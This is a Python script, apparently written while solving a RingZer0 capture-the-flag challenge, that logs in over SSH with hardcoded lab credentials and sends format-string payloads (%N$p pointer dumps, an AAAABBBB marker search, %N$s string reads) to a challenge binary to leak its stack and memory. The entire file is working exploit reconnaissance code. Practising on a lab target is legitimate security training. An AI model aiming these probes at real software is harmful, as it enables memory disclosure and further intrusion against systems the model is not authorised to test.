#!/usr/bin/env python3
import shlex

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10168
USER = "x64_user"
PASS = "rztpwnx64"


def connect():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username=USER, password=PASS, timeout=15, banner_timeout=15, auth_timeout=15, look_for_keys=False, allow_agent=False)
    return c


def run(c, payload: str) -> str:
    cmd = "/Challenges/level4 " + shlex.quote(payload)
    _stdin, stdout, stderr = c.exec_command(cmd, timeout=10)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    return out + err


def main():
    c = connect()
    try:
        print("=== NONCE:FORMAT-PROBE-168-CODEX-01 ===")
        payload = ".".join(f"%{i}$p" for i in range(1, 80))
        print(run(c, payload))
        print("=== marker search ===")
        payload = "AAAABBBB." + ".".join(f"%{i}$p" for i in range(1, 80))
        print(run(c, payload))
        print("=== string probes ===")
        for i in range(1, 60):
            out = run(c, f"IDX{i}:%{i}$s:END")
            clean = out.replace("\n", "\\n")
            print(f"{i}: {clean[:220]}")
    finally:
        c.close()


if __name__ == "__main__":
    main()
